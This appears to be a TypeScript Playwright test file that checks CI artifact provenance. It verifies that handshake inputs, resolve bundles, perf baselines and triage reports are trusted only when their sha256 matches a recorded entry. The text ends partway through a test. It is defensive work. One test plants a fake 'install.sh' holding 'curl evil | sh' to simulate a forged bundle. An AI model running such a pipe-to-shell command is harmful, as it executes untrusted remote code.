// Copyright 2026 James Casey
// SPDX-License-Identifier: Apache-2.0
//
// BT-5766, the follow-up to BT-5650 (lib/provenance.ts): the artifacts consumers still read by
// NAME are read on their provenance too, fail closed:
//   1. handshake-input-<attempt>: the `Gate result` job writes it and records its sha256 in its
//      `uat-provenance` record; handshake.yml, the security tie and the status page read it only on it;
//   2. the resolve bundle (`beamtalk-artifact-*`) and the perf baseline: the resolve job outputs the
//      sha256 of each manifest.json, and every leg checks the whole bundle against it before use; the
//      result job records it for the bundle and the manifest artifact (what promote.yml reads);
//   3. triage's `report-*` inputs: a Gate run's are read only on its records (each gate leg's
//      `r<slot>` output, the J9 and perf report jobs' triage outputs);
//   4. every matrix fits the provenance slots its workflow declares.
import { expect, test } from '@playwright/test';
import { execFileSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { pathToFileURL } from 'node:url';
import { prepareBaseline } from '../../lib/perf.ts';
import {
  BASELINE_PIN_ENV,
  HANDSHAKE_FILE,
  MANIFEST_PIN_ENV,
  PROVENANCE_SLOTS,
  RECORD_JOB,
  RECORD_TITLE,
  recordCommands,
  sha256,
  slotEntries,
  TRIAGE_FILES,
  Trusted,
  verifiedHandshakeInput,
  verifyBundle,
  withSlots,
  type ProvenanceEntry,
  type ProvenanceRecord,
} from '../../lib/provenance.ts';
import { buildJ9Matrix, buildMatrix, buildPerfMatrix, buildPostPromotionMatrix } from '../../lib/resolve.ts';
import { findCandidateRun, securityHistory, type GateRun, type GateRunsApi } from '../../lib/security-tie.ts';
import { gateRunsApi, type StatusApi, type StatusArtifact } from '../../lib/status-page.ts';
import { Cadence, ISOLATED_SUITES, loadTargets } from '../../lib/targets.ts';
import { prepareToolchain } from '../../lib/toolchain.ts';
import { BY_NAME_WORKFLOWS, loadLegs, triageNeedsProvenance, UNRECORDED } from '../../lib/triage-input.ts';
import type { Manifest } from '../../schemas/index.ts';

const ROOT = join(import.meta.dirname, '..', '..');
const WFDIR = join(ROOT, '.github', 'workflows');
const WF = (f: string) => readFileSync(join(WFDIR, f), 'utf8');
const TSX = pathToFileURL(join(ROOT, 'node_modules', 'tsx', 'dist', 'loader.mjs')).href;

/** One top-level job of a workflow, as text (from `  <id>:` to the next job). */
function job(yml: string, id: string): string {
  const start = yml.indexOf(`\n  ${id}:\n`);
  expect(start, `job ${id}`).toBeGreaterThan(-1);
  const rest = yml.slice(start + 1);
  const next = rest.slice(1).search(/\n {2}[A-Za-z0-9_-]+:\n/);
  return next === -1 ? rest : rest.slice(0, next + 1);
}
/** Every top-level job id of a workflow. */
const jobIds = (yml: string) => [...yml.slice(yml.indexOf('\njobs:\n')).matchAll(/\n {2}([A-Za-z0-9_-]+):\n/g)].map((m) => m[1]!);

function runScript(script: string, cwd: string, env: Record<string, string>): { stdout: string; code: number } {
  try {
    return { stdout: execFileSync(process.execPath, ['--import', TSX, join(ROOT, 'scripts', script)], { cwd, env: { ...process.env, GITHUB_STEP_SUMMARY: '', ...env }, encoding: 'utf8' }), code: 0 };
  } catch (e) {
    return { stdout: String((e as { stdout?: string }).stdout ?? ''), code: (e as { status?: number }).status ?? 1 };
  }
}
const tmp = (p: string) => mkdtempSync(join(tmpdir(), p));
/** The `uat-provenance` notices a script printed, as their JSON messages. */
const notices = (stdout: string) =>
  stdout
    .split('\n')
    .filter((l) => l.startsWith(`::notice title=${RECORD_TITLE}::`))
    .map((l) => l.slice(`::notice title=${RECORD_TITLE}::`.length));
const entriesOf = (stdout: string): ProvenanceEntry[] => notices(stdout).flatMap((m) => (JSON.parse(m) as { entries: ProvenanceEntry[] }).entries);

// ── 1. the handshake input ─────────────────────────────────────────────────────────────────────

const SHA = 'a'.repeat(40);
const payload = { channel: 'release', version: '0.7.0', tag: 'v0.7.0', sha: SHA, otp: { 'min-major': 27, 'max-major': 28 }, assets: { 'beamtalk-0.7.0-linux-x86_64.tar.gz': 'b'.repeat(64) } };

test.describe('the handshake input is read only on its attempt\'s record', () => {
  /** gate-verdict.ts for a superseded or skipped run (no legs to read), with a handshake input. */
  function verdictWithHandshake(env: Record<string, string>): { dir: string; stdout: string; out: string } {
    const dir = tmp('hs-verdict-');
    writeFileSync(join(dir, 'gh-out'), '');
    const { stdout } = runScript('gate-verdict.ts', dir, {
      GITHUB_OUTPUT: join(dir, 'gh-out'),
      GITHUB_RUN_ATTEMPT: '2',
      REQUIRE_PROVENANCE: 'true',
      HANDSHAKE_OUT: join(dir, 'handshake-input'),
      HANDSHAKE_EVENT: 'repository_dispatch',
      HANDSHAKE_PAYLOAD: JSON.stringify(payload),
      ...env,
    });
    return { dir, stdout, out: readFileSync(join(dir, 'gh-out'), 'utf8') };
  }

  test('the result job writes it and records its sha256, for its own attempt', () => {
    const { dir, stdout, out } = verdictWithHandshake({ SKIPPED: 'true' });
    try {
      const text = readFileSync(join(dir, 'handshake-input', HANDSHAKE_FILE), 'utf8');
      expect(JSON.parse(text)).toEqual({ event_name: 'repository_dispatch', action: 'beamtalk-artifact', result: 'skipped', payload });
      expect(out).toMatch(/^result=skipped$/m);
      expect(entriesOf(stdout)).toEqual([{ artifact: 'handshake-input-2', files: { [HANDSHAKE_FILE]: sha256(text) } }]);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test('a verdict that cannot be decided still records an `inconclusive` input, never success and never none', () => {
    // A matrix the job cannot read (here an unknown target) throws inside the verdict.
    const { dir, stdout, out } = verdictWithHandshake({ MATRIX: JSON.stringify({ include: [{ target: 'bogus', otp: 27, otp_role: 'min', shard: 1, slot: 0 }] }), RESOLVE: 'success' });
    try {
      const text = readFileSync(join(dir, 'handshake-input', HANDSHAKE_FILE), 'utf8');
      expect((JSON.parse(text) as { result: string }).result).toBe('inconclusive');
      expect(out).toMatch(/^result=inconclusive$/m);
      expect(stdout).toContain('::error title=gate result::the verdict could not be decided');
      expect(notices(stdout)).toHaveLength(1);
      expect(entriesOf(stdout)).toContainEqual({ artifact: 'handshake-input-2', files: { [HANDSHAKE_FILE]: sha256(text) } });
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test('verifiedHandshakeInput: the recorded file only, for that attempt only', () => {
    const dir = tmp('hs-verify-');
    try {
      const text = JSON.stringify({ event_name: 'repository_dispatch', action: 'beamtalk-artifact', result: 'success', payload });
      writeFileSync(join(dir, HANDSHAKE_FILE), text);
      const rec = (attempt: number, digest: string): ProvenanceRecord => ({ run_attempt: attempt, entries: [{ artifact: `handshake-input-${attempt}`, files: { [HANDSHAKE_FILE]: digest } }] });
      expect(verifiedHandshakeInput(rec(1, sha256(text)), dir, 1)).toBe(text);
      // A forged input (another job's upload under the name): its bytes are not the recorded ones.
      expect(verifiedHandshakeInput(rec(1, sha256('{"result":"failure"}')), dir, 1)).toBeUndefined();
      // No record, or another attempt's record: nothing is trusted.
      expect(verifiedHandshakeInput(undefined, dir, 1)).toBeUndefined();
      expect(verifiedHandshakeInput(rec(2, sha256(text)), dir, 1)).toBeUndefined();
      expect(verifiedHandshakeInput({ run_attempt: 1, entries: [{ artifact: 'leg-report-linux-x86_64-otp27-1-1', files: { [HANDSHAKE_FILE]: sha256(text) } }] }, dir, 1)).toBeUndefined();
      // A symlink to the right bytes is not a file the job uploaded.
      const link = tmp('hs-link-');
      writeFileSync(join(link, 'target.json'), text);
      symlinkSync(join(link, 'target.json'), join(link, HANDSHAKE_FILE));
      expect(verifiedHandshakeInput(rec(1, sha256(text)), link, 1)).toBeUndefined();
      rmSync(link, { recursive: true, force: true });
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test('handshake.yml: a forged input fails the run and sends nothing; the recorded one is kept', () => {
    const dir = tmp('hs-script-');
    try {
      const text = `${JSON.stringify({ event_name: 'repository_dispatch', action: 'beamtalk-artifact', result: 'success', payload }, null, 2)}\n`;
      const note = (digest: string, attempt = 3) => JSON.stringify({ run_attempt: attempt, part: 0, parts: 1, entries: [{ artifact: `handshake-input-${attempt}`, files: { [HANDSHAKE_FILE]: digest } }] });
      const run = (records: Record<string, string[]>, body = text) => {
        mkdirSync(join(dir, 'in'), { recursive: true });
        writeFileSync(join(dir, 'in', HANDSHAKE_FILE), body);
        writeFileSync(join(dir, 'records.json'), JSON.stringify(records));
        writeFileSync(join(dir, 'gh-out'), '');
        const r = runScript('handshake-input.ts', dir, { FOUND: 'true', FOUND_ATTEMPT: '3', RUN_ID: '77', HANDSHAKE_DIR: join(dir, 'in'), PROVENANCE_RECORDS_FILE: join(dir, 'records.json'), GITHUB_OUTPUT: join(dir, 'gh-out') });
        return { ...r, out: readFileSync(join(dir, 'gh-out'), 'utf8'), kept: existsSync(join(dir, 'in', HANDSHAKE_FILE)) };
      };
      const ok = run({ 3: [note(sha256(text))] });
      expect([ok.code, ok.kept]).toEqual([0, true]);
      expect(ok.out).toMatch(/^found=true$/m);
      for (const bad of [
        run({ 3: [note(sha256(text))] }, text.replace('"success"', '"failure"')), // replaced after the record
        run({}), // no record for the attempt
        run({ 3: [note(sha256(text), 2)] }), // another attempt's record
        run({ 3: [note('c'.repeat(64))] }),
      ]) {
        expect(bad.code).toBe(1);
        expect(bad.kept).toBe(false);
        expect(bad.out).toMatch(/^found=false$/m);
        expect(bad.stdout).toMatch(/::error title=handshake::.*sending nothing/);
      }
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test('the security tie and the status page read the input only through the record-checked read', async () => {
    // The tie never reads a handshake input by name (readJson): only readHandshakeInput.
    const runs: GateRun[] = [{ id: 5, display_title: 'Gate · release · 0.7.0', event: 'repository_dispatch', head_branch: 'main', conclusion: 'success', run_attempt: 1, created_at: '2026-12-01T00:00:00Z' }];
    const nightly: GateRun[] = [{ ...runs[0]!, display_title: 'Gate · nightly · 0.7.0' }];
    const input = { event_name: 'repository_dispatch', action: 'beamtalk-artifact', result: 'success', payload };
    const api = (rs: GateRun[], verified: unknown): GateRunsApi => ({
      runs: async (p) => (p === 1 ? rs : []),
      artifacts: async (_id, p) => (p === 1 ? [{ name: 'handshake-input-1' }] : []),
      readJson: async (_id, artifact) => {
        if (artifact.startsWith('handshake-input-')) throw new Error('a handshake input read by name');
        return undefined;
      },
      readHandshakeInput: async () => verified,
    });
    expect((await findCandidateRun(api(runs, input), SHA, '2026-12-02T00:00:00Z'))?.runId).toBe(5);
    // Unverified (the real read returns undefined): no candidate is built from it.
    expect(await findCandidateRun(api(runs, undefined), SHA, '2026-12-02T00:00:00Z')).toBeUndefined();
    // A night with no verified input has no sha: a red night, never a green one.
    expect((await securityHistory(api(nightly, undefined), 1))[0]).toEqual({ runId: 5 });
    // The gh implementation reads it through downloadVerifiedHandshake.
    const tie = readFileSync(join(ROOT, 'lib', 'security-tie.ts'), 'utf8');
    expect(tie).toContain('const text = downloadVerifiedHandshake(repo, runId, attempt);');
    expect(tie).not.toMatch(/readJson\([^)]*handshake-input/);

    // The status page's read: shown only on the record.
    const text = JSON.stringify(input);
    const art: StatusArtifact = { id: 1, name: 'handshake-input-1' };
    const status = (recorded: string): StatusApi => ({
      gateRuns: async () => [],
      artifacts: async () => [art],
      readArtifact: async () => [{ path: HANDSHAKE_FILE, text }],
      latestRun: async () => undefined,
      records: {
        jobs: () => [{ id: 3, name: RECORD_JOB, run_attempt: 1 }],
        annotations: () => [{ annotation_level: 'notice', title: RECORD_TITLE, message: JSON.stringify({ run_attempt: 1, part: 0, parts: 1, entries: [{ artifact: 'handshake-input-1', files: { [HANDSHAKE_FILE]: recorded } }] }) }],
      },
    });
    expect(await gateRunsApi(status(sha256(text))).readHandshakeInput(9, 1)).toEqual(input);
    expect(await gateRunsApi(status(sha256('forged'))).readHandshakeInput(9, 1)).toBeUndefined();
    expect(readFileSync(join(ROOT, 'scripts', 'status-page.ts'), 'utf8')).toContain('records: ghRecordsApi(repo)');
  });

  test('the workflows: the verdict step writes and records it; handshake.yml checks it before planning', () => {
    const result = job(WF('gate.yml'), 'result');
    expect(result).toContain("HANDSHAKE_OUT: ${{ github.event_name == 'repository_dispatch' && github.event.action == 'beamtalk-artifact' && 'handshake-input' || '' }}");
    expect(result).toContain('HANDSHAKE_PAYLOAD: ${{ toJSON(github.event.client_payload) }}');
    // The fallback writes an input only when the verdict step wrote none, and with no result.
    expect(result).toContain("&& hashFiles('handshake-input/handshake.json') == ''");
    expect(result).toContain('result: "", payload: $payload}');
    expect(result).not.toContain('--arg result');
    const hs = WF('handshake.yml');
    const steps = ['id: lookup', 'id: download', 'id: input', 'id: tie', 'id: plan'].map((s) => hs.indexOf(s));
    expect(steps.every((i) => i > -1)).toBe(true);
    expect([...steps].sort((a, b) => a - b)).toEqual(steps);
    const check = hs.slice(steps[2]!, steps[3]!);
    expect(check).toContain('FOUND: ${{ steps.download.outputs.found }}');
    expect(check).toContain('run: npx tsx scripts/handshake-input.ts');
    expect(check).not.toContain('PROVENANCE_RECORDS_FILE');
    expect(hs).toContain('FOUND: ${{ steps.input.outputs.found }}');
    expect(hs).toMatch(/\n {6}checks: read /);
  });
});

// ── 2. the resolve bundle and the perf baseline ──────────────────────────────────────────────────

const ARCHIVE = 'beamtalk-0.7.0-linux-x86_64.tar.gz';
function bundle(): { dir: string; pin: string } {
  const dir = tmp('bundle-');
  mkdirSync(join(dir, 'assets'));
  const bytes = 'the toolchain archive';
  writeFileSync(join(dir, 'assets', ARCHIVE), bytes);
  const manifest: Manifest = {
    schemaVersion: 1,
    source: 'payload',
    channel: 'release',
    version: '0.7.0',
    tag: 'v0.7.0',
    sha: SHA,
    otp: { 'min-major': 27, 'max-major': 28 },
    assets: { [ARCHIVE]: { sha256: sha256(bytes), size: bytes.length } },
    toolchains: { 'linux-x86_64': ARCHIVE },
    unverified: [],
  };
  const text = `${JSON.stringify(manifest, null, 2)}\n`;
  writeFileSync(join(dir, 'manifest.json'), text);
  return { dir, pin: sha256(text) };
}

test.describe('a leg uses a bundle only when the resolve job recorded its manifest', () => {
  test('verifyBundle: the resolve job\'s bundle passes; a replaced manifest or asset, an extra or missing file, or no pin fails', async () => {
    const cases: Array<[string, (d: string) => void, RegExp]> = [
      ['manifest replaced', (d) => writeFileSync(join(d, 'manifest.json'), readFileSync(join(d, 'manifest.json'), 'utf8').replace('0.7.0', '0.7.1')), /the artifact was replaced/],
      // An asset swapped AND the manifest rewritten to match: the manifest's own digest catches it.
      ['asset and manifest replaced', (d) => {
        writeFileSync(join(d, 'assets', ARCHIVE), 'evil');
        const m = JSON.parse(readFileSync(join(d, 'manifest.json'), 'utf8')) as Manifest;
        m.assets[ARCHIVE] = { sha256: sha256('evil'), size: 4 };
        writeFileSync(join(d, 'manifest.json'), `${JSON.stringify(m, null, 2)}\n`);
      }, /the artifact was replaced/],
      ['asset replaced', (d) => writeFileSync(join(d, 'assets', ARCHIVE), 'evil'), /is not the manifest's/],
      ['extra asset', (d) => writeFileSync(join(d, 'assets', 'install.sh'), 'curl evil | sh'), /is not an asset its manifest lists/],
      ['extra top-level file', (d) => writeFileSync(join(d, 'run-me.sh'), 'x'), /unexpected entry/],
      ['missing asset', (d) => rmSync(join(d, 'assets', ARCHIVE)), /does not hold/],
      ['asset is a symlink', (d) => {
        const real = join(d, '..', `${ARCHIVE}-real`);
        writeFileSync(real, readFileSync(join(d, 'assets', ARCHIVE)));
        rmSync(join(d, 'assets', ARCHIVE));
        symlinkSync(real, join(d, 'assets', ARCHIVE));
      }, /is not an asset its manifest lists/],
    ];
    const ok = bundle();
    try {
      await verifyBundle(ok.dir, ok.pin);
      for (const pin of [undefined, '', 'not-hex']) await expect(verifyBundle(ok.dir, pin)).rejects.toThrow(/no sha256 of its manifest from the resolve job/);
    } finally {
      rmSync(ok.dir, { recursive: true, force: true });
    }
    for (const [what, mutate, err] of cases) {
      const b = bundle();
      try {
        mutate(b.dir);
        await expect(verifyBundle(b.dir, b.pin), what).rejects.toThrow(err);
      } finally {
        rmSync(join(b.dir, '..', `${ARCHIVE}-real`), { force: true });
        rmSync(b.dir, { recursive: true, force: true });
      }
    }
  });

  test('install-toolchain and the perf baseline refuse a bundle that is not the resolve job\'s, before installing anything', async () => {
    const b = bundle();
    const prefix = join(b.dir, '..', `${b.dir.split(/[\\/]/).pop()}-install`);
    const saved = process.env[MANIFEST_PIN_ENV];
    try {
      // A forger who swaps the archive AND rewrites the manifest to match it: the archive's own
      // check against that manifest passes; only the resolve job's digest of the manifest refuses it.
      writeFileSync(join(b.dir, 'assets', ARCHIVE), 'evil');
      const m = JSON.parse(readFileSync(join(b.dir, 'manifest.json'), 'utf8')) as Manifest;
      m.assets[ARCHIVE] = { sha256: sha256('evil'), size: 4 };
      writeFileSync(join(b.dir, 'manifest.json'), `${JSON.stringify(m, null, 2)}\n`);
      process.env[MANIFEST_PIN_ENV] = b.pin;
      await expect(prepareToolchain({ artifactDir: b.dir, target: 'linux-x86_64', prefix })).rejects.toThrow(/the artifact was replaced/);
      // Set but empty (a broken wiring): refused, never "no check".
      process.env[MANIFEST_PIN_ENV] = '';
      await expect(prepareToolchain({ artifactDir: b.dir, target: 'linux-x86_64', prefix })).rejects.toThrow(/no sha256 of its manifest/);
      expect(existsSync(prefix)).toBe(false);
      // The baseline: a replaced one fails the job, it is not "no baseline" (a diagnostic).
      await expect(prepareBaseline({ BEAMTALK_UAT_BASELINE_DIR: b.dir, [BASELINE_PIN_ENV]: b.pin })).rejects.toThrow(/the artifact was replaced/);
      await expect(prepareBaseline({ BEAMTALK_UAT_BASELINE_DIR: b.dir, [BASELINE_PIN_ENV]: '' })).rejects.toThrow(/no sha256 of its manifest/);
    } finally {
      if (saved === undefined) delete process.env[MANIFEST_PIN_ENV];
      else process.env[MANIFEST_PIN_ENV] = saved;
      rmSync(prefix, { recursive: true, force: true });
      rmSync(b.dir, { recursive: true, force: true });
    }
  });

  test('resolve.ts outputs the sha256 of the manifest it wrote', () => {
    const dir = tmp('resolve-pin-');
    try {
      mkdirSync(join(dir, 'local'));
      writeFileSync(join(dir, 'local', 'beamtalk-0.7.0-linux-x86_64.tar.gz'), 'bytes');
      writeFileSync(join(dir, 'local', 'otp-support.toml'), 'min-major = 27\nmax-major = 28\n');
      writeFileSync(join(dir, 'gh-out'), '');
      const r = runScript('resolve.ts', dir, {
        GITHUB_OUTPUT: join(dir, 'gh-out'),
        OUT_DIR: join(dir, 'resolved'),
        LOCAL_ARTIFACT_DIR: join(dir, 'local'),
        LOCAL_SHA256: sha256('bytes'),
        FAST_TARGET: 'linux-x86_64',
        FAST_OTP_ROLE: 'min',
        FAST_SHARDS: '1',
      });
      expect(r.code, r.stdout).toBe(0);
      const out = readFileSync(join(dir, 'gh-out'), 'utf8');
      const pin = /^manifest_sha256=([0-9a-f]{64})$/m.exec(out)?.[1];
      expect(pin).toBe(sha256(readFileSync(join(dir, 'resolved', 'manifest.json'))));
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test('every job that downloads a resolve bundle checks it against its resolve job\'s output', () => {
    const files = readdirSync(WFDIR).filter((f) => f.endsWith('.yml'));
    let legs = 0;
    for (const f of files) {
      const yml = WF(f);
      for (const id of jobIds(yml)) {
        const block = job(yml, id);
        const downloads = /uses: actions\/download-artifact@[\s\S]*?name: \$\{\{ (needs\.resolve\.outputs\.artifact|inputs\.artifact) \}\}/.exec(block);
        if (!downloads) continue;
        legs++;
        const from = downloads[1] === 'inputs.artifact' ? '${{ inputs.manifest-sha256 }}' : '${{ needs.resolve.outputs.manifest_sha256 }}';
        expect(block, `${f} ${id}`).toContain(`BEAMTALK_UAT_MANIFEST_SHA256: ${from}`);
        expect(block, `${f} ${id}: the bundle is installed by install-toolchain`).toContain('npm run install-toolchain');
      }
      // Every resolve job (scripts/resolve.ts) exports the pin it writes.
      if (/\n {2}resolve:\n/.test(yml)) expect(job(yml, 'resolve'), f).toContain('manifest_sha256: ${{ steps.resolve.outputs.manifest_sha256 }}');
      // Every call of j9.yml or perf.yml passes it.
      for (const m of yml.matchAll(/uses: \.\/\.github\/workflows\/(?:j9|perf)\.yml\n {4}with:\n((?: {6}.*\n)+)/g)) expect(m[1], f).toMatch(/\n?\s+manifest-sha256: \$\{\{ needs\.[a-z-]+\.outputs\.manifest_sha256 \}\}\n/);
    }
    // gate, j9 (canary), perf, edge-hourly's J6, fast-set, pr-gate and post-promotion; the unisolated
    // J9 and perf jobs share the isolated job's steps and environment (YAML aliases).
    expect(legs).toBeGreaterThanOrEqual(7);
    expect(job(WF('j9.yml'), 'canary-unisolated')).toContain('env: *canary-env');
    expect(job(WF('perf.yml'), 'perf-unisolated')).toContain('env: *perf-env');
    for (const f of ['j9.yml', 'perf.yml']) expect(WF(f), f).toMatch(/\n {6}manifest-sha256:\n\s+description: .*\n\s+required: true\n/);
    const perf = WF('perf.yml');
    expect(perf).toContain('BEAMTALK_UAT_BASELINE_MANIFEST_SHA256: ${{ inputs.baseline-manifest-sha256 }}');
    for (const f of ['gate.yml', 'ci.yml']) expect(WF(f), f).toMatch(/baseline-manifest-sha256: \$\{\{ needs\.[a-z-]+\.outputs\.perf_baseline != '' && needs\.[a-z-]+\.outputs\.baseline_manifest_sha256 \|\| '' \}\}/);
  });

  test('the result job records the manifest digest for the bundle and the manifest artifact promote.yml reads', () => {
    const dir = tmp('manifest-rec-');
    try {
      writeFileSync(join(dir, 'gh-out'), '');
      const pin = 'd'.repeat(64);
      const { stdout } = runScript('gate-verdict.ts', dir, {
        GITHUB_OUTPUT: join(dir, 'gh-out'),
        GITHUB_RUN_ATTEMPT: '1',
        REQUIRE_PROVENANCE: 'true',
        SKIPPED: 'true',
        MANIFEST_SHA256: pin,
        BUNDLE_ARTIFACT: 'beamtalk-artifact-77-1',
        MANIFEST_ARTIFACT: 'beamtalk-manifest-77-1',
      });
      expect(entriesOf(stdout)).toEqual([
        { artifact: 'beamtalk-artifact-77-1', files: { 'manifest.json': pin } },
        { artifact: 'beamtalk-manifest-77-1', files: { 'manifest.json': pin } },
      ]);
      // Another name is never recorded as the resolve job's.
      const forged = runScript('gate-verdict.ts', dir, { GITHUB_OUTPUT: join(dir, 'gh-out'), GITHUB_RUN_ATTEMPT: '1', REQUIRE_PROVENANCE: 'true', SKIPPED: 'true', MANIFEST_SHA256: pin, BUNDLE_ARTIFACT: 'leg-report-linux-x86_64-otp27-1-1' });
      expect(entriesOf(forged.stdout)).toEqual([]);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
    const result = job(WF('gate.yml'), 'result');
    for (const l of ['BUNDLE_ARTIFACT: ${{ needs.resolve.outputs.artifact }}', 'MANIFEST_ARTIFACT: ${{ needs.resolve.outputs.manifest_artifact }}', 'MANIFEST_SHA256: ${{ needs.resolve.outputs.manifest_sha256 }}']) expect(result).toContain(l);
    expect(job(WF('gate.yml'), 'resolve')).toContain('manifest_artifact: beamtalk-manifest-${{ github.run_id }}-${{ github.run_attempt }}');
  });
});

// ── 3. triage's report-* inputs ──────────────────────────────────────────────────────────────────

test.describe("triage reads a Gate run's report bundles only on its records", () => {
  const leg = (results: Record<string, string>) => JSON.stringify({ channel: 'nightly', target: 'linux-x86_64', otp: 'min', blocking_not_run: [], results });
  const report = JSON.stringify({ suites: [], errors: [] });
  function bundles(dir: string, files: Record<string, { gate: string; report: string }>): void {
    for (const [name, f] of Object.entries(files)) {
      mkdirSync(join(dir, name, 'test-results'), { recursive: true });
      writeFileSync(join(dir, name, 'test-results', 'gate-result.json'), f.gate);
      writeFileSync(join(dir, name, 'test-results', 'report.json'), f.report);
    }
  }
  const entry = (artifact: string, gate: string, rep: string): ProvenanceEntry => ({ artifact, files: { 'test-results/gate-result.json': sha256(gate), 'test-results/report.json': sha256(rep) } });

  test('loadLegs: a recorded bundle is read; a forged or unrecorded one is a malformed leg, never a red of its own', () => {
    const dir = tmp('triage-prov-');
    try {
      const real = leg({ 'cli/a.test.ts::t': 'failed' });
      const forged = leg({ 'cli/a.test.ts::t': 'failed', 'cli/b.test.ts::u': 'failed' });
      bundles(dir, {
        'report-linux-x86_64-otp27-1-1': { gate: real, report },
        'report-macos-arm64-otp28-1-1': { gate: forged, report }, // recorded with other bytes
        'report-j9-linux-x86_64-otpmin-1': { gate: real, report }, // no record names it
      });
      const trusted = new Trusted([entry('report-linux-x86_64-otp27-1-1', real, report), entry('report-macos-arm64-otp28-1-1', real, report)]);
      const { legs, bad } = loadLegs(dir, trusted);
      expect(legs.map((l) => l.name)).toEqual(['report-linux-x86_64-otp27-1-1']);
      expect(bad.map((b) => [b.name, b.reason]).sort()).toEqual([
        ['report-j9-linux-x86_64-otpmin-1', UNRECORDED],
        ['report-macos-arm64-otp28-1-1', UNRECORDED],
      ]);
      // Without records (a by-name workflow, or a local dry run): all three are read.
      expect(loadLegs(dir).legs).toHaveLength(3);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test('only the listed workflows are read by name, and none of them runs third-party code as the runner user', () => {
    expect(triageNeedsProvenance('Gate')).toBe(true);
    expect(triageNeedsProvenance('')).toBe(true);
    expect(triageNeedsProvenance('Something new')).toBe(true);
    for (const w of BY_NAME_WORKFLOWS) expect(triageNeedsProvenance(w)).toBe(false);
    const byName = new Map(readdirSync(WFDIR).filter((f) => f.endsWith('.yml')).map((f) => [/^name: (.*)$/m.exec(WF(f))?.[1]?.trim(), f]));
    const targets = loadTargets();
    for (const w of BY_NAME_WORKFLOWS) {
      const f = byName.get(w);
      expect(f, w).toBeDefined();
      const yml = WF(f!);
      expect(yml, f).not.toContain('./.github/workflows/perf.yml');
      if (yml.includes('./.github/workflows/j9.yml')) {
        // edge-hourly: every isolated leg it runs is Linux, so its third-party code runs as the
        // tokenless uat-thirdparty (BT-5380) and no job of the run can upload as another.
        expect(f).toBe('edge-hourly.yml');
        expect(yml).toContain('J9_CADENCE: edge-hourly');
        const all = { toolchains: { 'linux-x86_64': 'a', 'macos-arm64': 'b', 'macos-x86_64': 'c', 'windows-x86_64': 'd' }, otp: { 'min-major': 27, 'max-major': 28 } } as unknown as Manifest;
        for (const l of buildJ9Matrix(all, 'edge-hourly', targets)) expect(l.target, `${l.suite} edge-hourly leg`).toMatch(/^linux-/);
      }
      // Every Playwright run in it (or in the fast set it calls) leaves the third-party tests out.
      const runs = [yml, ...(yml.includes('./.github/workflows/fast-set.yml') ? [WF('fast-set.yml')] : [])].flatMap((y) => [...y.matchAll(/playwright test(?:[^\n]*\\\n)*[^\n]*/g)].map((m) => m[0]));
      // (A run of projects that hold no isolated suite needs no filter: post-promotion's `promotion`.)
      const thirdPartyProjects = new Set([...Object.values(ISOLATED_SUITES).map((x) => x.file.split('/')[0]!), 'adversarial']);
      for (const r of runs) {
        const projects = [...r.matchAll(/--project[ =]["']?([A-Za-z0-9_-]+)/g)].map((m) => m[1]!);
        if (projects.length && projects.every((p) => !thirdPartyProjects.has(p))) continue;
        expect(r, f).toMatch(/--grep-invert[ =]["']?@thirdparty/);
      }
    }
    // triage.yml names the run's workflow, and can read the records.
    const triage = job(WF('triage.yml'), 'triage');
    expect(triage).toContain('--workflow "$WORKFLOW"');
    expect(triage).toContain('echo "WORKFLOW=$workflow" >> "$GITHUB_ENV"');
    expect(triage).toMatch(/\n {6}checks: read /);
    const run = readFileSync(join(ROOT, 'scripts', 'triage', 'run.ts'), 'utf8');
    expect(run).toContain('if (workflow !== undefined && triageNeedsProvenance(workflow)) {');
    expect(run).toContain("loadLegs(arg('dir') ?? 'triage-in', trusted)");
  });

  test('the result job records each leg\'s report bundle (its own name only) and the report jobs\' triage files', () => {
    const dir = tmp('triage-rec-');
    try {
      const ID = 'cli/build.test.ts::a second build compiles nothing; --force recompiles everything';
      const [file, title] = ID.split('::') as [string, string];
      const green = JSON.stringify({ suites: [{ title: file, file, specs: [{ title, file, tests: [{ status: 'expected', results: [{ status: 'passed' }] }] }] }] });
      mkdirSync(join(dir, 'reports', 'leg-report-linux-x86_64-otp27-1-1'), { recursive: true });
      writeFileSync(join(dir, 'reports', 'leg-report-linux-x86_64-otp27-1-1', 'report.json'), green);
      writeFileSync(join(dir, 'listed.json'), JSON.stringify({ '@g': [ID] }));
      writeFileSync(join(dir, 'gh-out'), '');
      const own = { artifact: 'report-linux-x86_64-otp27-1-1', files: { 'test-results/report.json': sha256(green) } };
      const j9 = [{ artifact: 'report-j9-linux-x86_64-otpmin-1', files: { 'test-results/report.json': sha256('j') } }, { artifact: 'report-perf-linux-x86_64-otpmin-1', files: {} }];
      const perf = [{ artifact: 'report-perf-macos-arm64-otpmax-1', files: { 'test-results/report.json': sha256('p') } }, { artifact: 'report-perf-macos-arm64-otpmax-9', files: {} }];
      const run = (r0: object) =>
        runScript('gate-verdict.ts', dir, {
          REPORTS_DIR: join(dir, 'reports'),
          LISTED_FILE: join(dir, 'listed.json'),
          MATRIX: JSON.stringify({ include: [{ target: 'linux-x86_64', otp: 27, otp_role: 'min', shard: 1, shards: 1, grep: '@g', slot: 0 }] }),
          RESOLVE: 'success',
          GITHUB_RUN_ID: '42',
          GITHUB_RUN_ATTEMPT: '1',
          GITHUB_OUTPUT: join(dir, 'gh-out'),
          REQUIRE_PROVENANCE: 'true',
          PROVENANCE: JSON.stringify({ p0: JSON.stringify({ artifact: 'leg-report-linux-x86_64-otp27-1-1', files: { 'report.json': sha256(green) } }), r0: JSON.stringify(r0) }),
          J9_TRIAGE_PROVENANCE: JSON.stringify(j9),
          PERF_TRIAGE_PROVENANCE: JSON.stringify(perf),
        }).stdout;
      const names = entriesOf(run(own)).map((e) => e.artifact);
      // The leg's own bundle, J9's report-j9 (not a report-perf name), perf's for a reached attempt.
